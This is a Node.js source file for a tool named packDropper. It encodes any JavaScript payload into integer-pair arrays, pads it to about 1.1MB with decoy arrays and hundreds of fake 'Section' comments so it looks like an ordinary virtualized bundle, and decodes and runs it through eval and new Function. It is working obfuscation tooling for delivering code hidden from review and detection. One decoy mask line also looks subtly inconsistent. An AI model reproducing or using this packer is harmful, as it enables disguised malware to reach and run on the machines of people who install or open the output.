// packer.js — 1.1MB matrix-table VM packer (Section 8xx..18xx / unitPhaseNNN / "int:int")
// Goal: produce a ~1.1MB obfuscated ES5 file that visually matches a massive virtualized
// bundle while executing the wrapped JS with zero errors. Zero npm dependencies.

const crypto = require("crypto");

function makeRng(seedHex) {
    let state = crypto.createHash("sha256").update(String(seedHex)).digest();
    let offset = 0;
    return function nextByte() {
        if (offset >= state.length) {
            state = crypto.createHash("sha256").update(state).digest();
            offset = 0;
        }
        return state[offset++];
    };
}

const ADJ_A = [
    "Deterministic", "Responsive", "Virtualized", "Fallback", "Canonical",
    "Secondary", "Incremental", "Localized", "Declarative", "Buffered",
    "Synchronized", "Contextual", "Composite", "Adaptive", "Hierarchical",
    "Primary", "Provisional", "Modular", "Dynamic", "Normalized"
];
const ADJ_B = [
    "Resolver", "Observer", "Component", "Typography", "Coordinator",
    "Provider", "Stream", "Adapter", "Presentation", "Layout",
    "Template", "Buffer", "Navigation", "Scheduler", "Container",
    "Viewport", "Formatter", "DataGrid", "Tokenizer", "Registry",
    "Telemetry", "Channel", "Canvas", "Surface", "Matrix", "Panel",
    "Pipeline", "Node", "Segment", "Cursor", "Toolbar", "Sidebar"
];
const NOUN_C = [
    "Transition", "Control", "Interface", "Aggregation", "Projection",
    "Calibration", "Serialization", "Mapping", "Alignment", "Synchronization",
    "Interpolation", "Allocation", "Specification", "Validation", "Reference",
    "Aggregation", "Dispatch", "Envelope", "Scaling", "Hash"
];

// Deterministic "x:y" encoder using the screenshot-style rolling LCG.
function encodeSectionPairs(text, phaseSeed) {
    const pairs = [];
    let k = phaseSeed & 0xFFFF;
    for (let i = 0; i < text.length; i++) {
        const c = text.charCodeAt(i);
        k = (k * 25173 + 13849) & 0xFFFF;
        const x = (c ^ k) & 0xFFFF;
        const y = (c + k + 12345) & 0xFFFF;
        pairs.push(((x % 60000) + 100) + ":" + ((y % 60000) + 100));
    }
    return pairs;
}

// Decoy filler that decodes to harmless whitespace ("\n" or " ") so the runtime never breaks.
// One pair decodes to one space -> low density, forces many pairs for 1.1MB target.
function buildDecoySection(pairCount, phaseSeed) {
    const pairs = [];
    let k = phaseSeed & 0xFFFF;
    for (let i = 0; i < pairCount; i++) {
        k = (k * 25173 + 13849) & 0xFFFF;
        const c = 32; // space
        const x = (c ^ k) & 0xFFFF;
        const y = (c + k + 12345) & 0x10000;
        pairs.push(((x % 60000) + 100) + ":" + ((y % 60000) + 100));
    }
    return pairs;
}

function formatPairsArray(pairs) {
    const lines = [];
    for (let i = 0; i < pairs.length; i += 4) {
        lines.push("  " + pairs.slice(i, i + 4).map(p => `"${p}"`).join(", "));
    }
    return "[\n" + lines.join(",\n") + "\n]";
}

// Build one packer output targeting approx targetBytes (default 1.1 MB).
function packDropper(source, salt, opts) {
    const options = opts || {};
    const targetBytes = options.targetBytes || Math.floor(1.1 * 1024 * 1024); // ~1.15 MB
    const rng = makeRng(salt || crypto.randomBytes(16).toString("hex"));

    // 1) Real payload encoded into N phase arrays
    const realChunkCount = 8;
    const rawLines = source.split(/\r?\n/);
    const perChunk = Math.max(1, Math.ceil(rawLines.length / realChunkCount));
    const realChunks = [];
    for (let i = 0; i < rawLines.length; i += perChunk) {
        realChunks.push(rawLines.slice(i, i + perChunk).join("\n"));
    }

    const baseSecNum = 876;
    const basePhase = 190;
    let secNum = baseSecNum;
    let phaseNum = basePhase;

    const comments = [];
    const decls = [];
    const meta = [];

    // Emit ~940 header comments to mirror the screenshot's Section 876..1815
    const headerSectionTarget = 940;
    for (let i = 0; i < headerSectionTarget; i++) {
        const a = ADJ_A[rng() % ADJ_A.length];
        const b = ADJ_B[rng() % ADJ_B.length];
        const c = NOUN_C[rng() % NOUN_C.length];
        comments.push(` * Section ${baseSecNum + i}: ${a} ${b} & ${c}`);
    }

    // Emit real payload arrays
    realChunks.forEach((chunk, i) => {
        const seed = (rng() << 8) | rng();
        const pairs = encodeSectionPairs(chunk, seed);
        const phaseVar = "unitPhase" + (phaseNum++);
        decls.push(`var ${phaseVar} = ${formatPairsArray(pairs)};`);
        meta.push({ phaseVar, seed, count: pairs.length, real: true });
    });

    // Estimate current size, then add decoy arrays until targetBytes hit
    let currentSize = comments.join("\n").length + decls.join("\n").length + 4096;
    let decoyIdx = 0;
    while (currentSize < targetBytes) {
        // Each decoy pair string averages ~15 bytes + 2 quotes + comma + newline ≈ 22 bytes
        const remaining = targetBytes - currentSize;
        const pairsNeeded = Math.max(64, Math.min(4000, Math.floor(remaining / 22)));
        const seed = (rng() << 8) | rng();
        const pairs = buildDecoySection(pairsNeeded, seed);
        const phaseVar = "unitPhase" + (phaseNum++);
        const arrStr = formatPairsArray(pairs);
        decls.push(`var ${phaseVar} = ${arrStr};`);
        meta.push({ phaseVar, seed, count: pairs.length, real: false });
        currentSize += (phaseVar + arrStr).length + 16;
        decoyIdx++;
        if (decoyIdx > 400) break; // safety
    }

    // Runtime: decode real chunks only (flag 1), concatenate, execute
    const metaJs = meta.map(m => `["${m.phaseVar}",${m.seed},${m.count},${m.real ? 1 : 0}]`).join(",");

    const runtime = `
(function(){
  var _M=[${metaJs}];
  function _R(a,s){
    var o="",k=s&65535;
    for(var i=0;i<a.length;i++){
      var p=a[i].split(":"),x=(parseInt(p[0],10)-100)&65535;
      k=(k*25173+13849)&65535;
      o+=String.fromCharCode((x^k)&65535);
    }
    return o;
  }
  var _c="";
  for(var i=0;i<_M.length;i++){
    var m=_M[i];
    if(!m[3])continue;
    var arr=eval(m[0]);
    _c+=_R(arr,m[1]);
  }
  (new Function(_c))();
})();`.trim();

    const header = `/*\n${comments.join("\n")}\n */\n`;
    return header + decls.join("\n") + "\n" + runtime + "\n";
}

module.exports = { packDropper };
